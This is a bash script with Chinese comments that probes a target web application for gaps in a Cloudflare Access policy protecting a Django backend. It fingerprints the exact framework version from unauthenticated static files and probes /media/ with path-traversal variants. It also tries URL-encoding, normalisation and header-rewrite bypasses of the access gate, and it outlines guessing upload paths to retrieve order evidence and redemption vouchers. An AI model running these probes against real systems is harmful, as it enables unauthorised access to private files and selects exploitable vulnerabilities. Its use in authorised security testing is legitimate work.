#!/usr/bin/env bash
# =============================================================================
# Cloudflare Access 前缀策略覆盖范围核查（Django 后台场景）
#
# 判什么：CF Access 只接管了少数「路由前缀」（如 /django/、/api/admin/、/admin-console/），
#         同一 Django 应用的 /static/ 与 /media/ 完全在策略之外 →
#           ① 匿名可读后台静态资源 → 精确框架/组件版本指纹
#           ② /media/ 返回 403 而非 404 → MEDIA_ROOT 真实存在且无任何访问控制
#
# 用法：
#   bash cf_access_scope_gap_django.sh https://<target>
#   ADMIN_PREFIX=/django/ bash cf_access_scope_gap_django.sh https://<target>
#
# 前置：
#   · 桌面浏览器 UA（不少后端按 UA 拦自动化客户端，curl 默认 UA 会得到假阴性）
#   · curl -sk --noproxy '*'（本机 mitm 代理对这类目标常全超时 → 假阴性）
#   · 路径类测试必须 --path-as-is，否则客户端自己把 ../ %2e%2e 归一化掉
# =============================================================================
set -u
T="${1:?usage: $0 https://<target>}"; T="${T%/}"
AP="${ADMIN_PREFIX:-/django/}"
UA="${UA:-Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36}"

hit() {  # $1=label  $2=path
  local label="$1" path="$2" out code size ct loc
  out=$(curl -sk --noproxy '*' --path-as-is -m 30 -A "$UA" -D /tmp/cfag.hdr \
        -o /tmp/cfag.body -w '%{http_code} %{size_download} %{content_type}' \
        "$T$path" 2>/dev/null)
  set -- $out; code="$1"; size="$2"; ct="${3:-}"
  loc=$(grep -i '^location:' /tmp/cfag.hdr 2>/dev/null | head -1 | tr -d '\r')
  printf '[%-22s] %-50s %s %7sB %s %s\n' "$label" "$path" "$code" "$size" "${ct:0:26}" "${loc:0:64}"
}

echo "== 0) 应用层基线（先排除整站不可达/被边缘拦截）"
hit baseline      "/api/health/"
hit django-404    "/api/zzz-nonexist-9137/"
echo "   判据：health 200 JSON = 打到真实应用；django 404 固定形态（如 179B text/html）"
echo "         与 CF 302 / nginx 404(548B) 三者要能区分开"
echo

echo "== 1) 受保护前缀（阳性对照）：应 302 到 <team>.cloudflareaccess.com/cdn-cgi/access/login/<host>"
hit protected-admin       "$AP"
hit protected-admin-login "$AP"login/
hit protected-api         "/api/admin/"
hit protected-alt         "/admin-console/"
echo "   ↑ 302 + Set-Cookie: CF_AppSession=... 即 Access 在位；记下 team 域名用于回验"
echo

echo "== 2) 同一应用的 /static/（核心缺口）：匿名 200 即策略未覆盖"
hit static-admin-css     "/static/admin/css/base.css"
hit static-admin-js      "/static/admin/js/core.js"
hit static-theme-js      "/static/admin/js/theme.js"
hit static-unusable-js   "/static/admin/js/unusable_password_field.js"
hit static-unusable-css  "/static/admin/css/unusable_password_field.css"
hit static-jquery        "/static/admin/js/vendor/jquery/jquery.min.js"
hit static-select2       "/static/admin/js/vendor/select2/select2.full.min.js"
hit static-datetime      "/static/admin/js/admin/DateTimeShortcuts.js"
hit static-drf-css       "/static/rest_framework/css/bootstrap.min.css"
hit static-drf-js        "/static/rest_framework/js/default.js"
echo "   注：这些只是静态资源，不含用户数据；价值是精确版本指纹 + 证明后台确实存在"
echo

echo "== 3) 版本指纹（对取到的文件内容判定，不做猜测）"
curl -sk --noproxy '*' -A "$UA" "$T/static/admin/js/theme.js" -o /tmp/cfag_theme.js
if [ -s /tmp/cfag_theme.js ]; then
  echo "-- theme.js 关键串（三态 auto/light/dark 循环 = Django 5.2+ 独有）"
  grep -oE 'prefers-color-scheme[^"]*|"auto"|"light"|"dark"' /tmp/cfag_theme.js | sort | uniq -c | sort -rn | head
  printf '   setTheme("auto") 出现次数: %s\n' "$(grep -c 'setTheme("auto")' /tmp/cfag_theme.js)"
fi
curl -sk --noproxy '*' -A "$UA" "$T/static/admin/js/vendor/jquery/jquery.min.js" -o /tmp/cfag_jq.js
[ -s /tmp/cfag_jq.js ] && printf '   jquery banner: %s\n' "$(head -c 120 /tmp/cfag_jq.js | tr -d '\n')"
echo "   判读：theme.js 三态 → Django >=5.2；unusable_password_field.(js|css) 200 → >=5.1（5.1 引入）"
echo "         两者齐备且三态在 → 判 Django 5.2.x，可据此排除 5.1 与 4.2 的 CVE 面"
echo

echo "== 4) /media/（MEDIA_ROOT）：403 ≠ 404 即目录真实存在且不在策略内"
hit media-root        "/media/"
hit media-dot         "/media/."
hit media-via-static  "/static/../media/"
hit media-enc         "/static/%2e%2e/media/"
echo "   403 + nginx 原生 body → 目录存在、autoindex 关闭、无鉴权；404 → 未对外服务或不存在"
echo

echo "== 5) 归一化变体（已知全部 302 —— 记录在案，别重复投入）"
for p in "//django/admin/" "/django//admin/" "/Django/admin/" "/django/./admin/" \
         "/django/admin/../admin/" "/django/admin;/" "/django/admin%2f" \
         "/%64jango/admin/" "/django/%61dmin/login/" "/django%2fadmin/" "/django%252fadmin/"; do
  hit norm "$p"
done
echo "   注：%2f/%252f 类落 nginx 原生 404(548B) —— 绕过 CF 但没到 Django，只能当源站路径存在性信道"
echo

echo "== 6) 头部重写（同样无效，用于判死）"
for h in "X-Original-URL: ${AP}admin/" "X-Rewrite-URL: ${AP}admin/" "X-Forwarded-Prefix: ${AP}admin"; do
  printf '%-42s %s\n' "${h%%:*}" "$(curl -sk --noproxy '*' -o /dev/null -w '%{http_code}' -H "$h" -A "$UA" "$T/")"
done

cat <<'EOF'

== 成立三件套（缺一不立）==
 A. 受保护前缀 302 → *.cloudflareaccess.com/cdn-cgi/access/login/<host>
    （Access 在位；不是 WAF 挑战页，也不是应用自己的登录跳转）
 B. 同应用 /static/admin/*、/static/rest_framework/* 匿名 200，
    且能取到 theme.js / unusable_password_field.js 等版本判别文件
 C. /media/ 返回 403（nginx 原生）而非 404 → 目录存在且无访问控制

== 失败/排查 ==
 · /static/ 也 302        → 策略覆盖了静态前缀，无缺口
 · /static/ 404|548(nginx)→ 静态不在该前缀，从首页 HTML 的 <link href> 反推真实 STATIC_URL
 · /media/ 404            → MEDIA_ROOT 未对外服务或不存在，此路不通
 · 全部 200 但为 HTML     → SPA 兜底，打到的不是 Django 静态层
 · code=000 / 超时        → 走了代理，加 --noproxy '*'
 · 拿不到 csrftoken       → 正常：登录页恒 302，弱口令/验证码爆破没有投递点

== 往下走（本条只到「目录可达」，未取到任何文件）==
 Django 默认 upload_to 形如 /media/<app>/<yyyy>/<mm>/<dd>/<原始文件名>。
 先从前端 bundle、静态资源里的 model 名、导出文件名规律推目录段，再逐个探；
 命中 200 才算真拿到订单证据/兑换凭证。目录猜不中 ≠ 未受保护不成立。

== 边界 ==
 静态资源本身不含用户数据；能拿到的是「框架/组件精确版本 + 后台是否存在 + MEDIA_ROOT 可达」。
 据版本挑 CVE 时先核对是否需要应用层可控 QuerySet 展开等前置（黑盒常不可触发），
 别把版本指纹误报成可利用漏洞。
EOF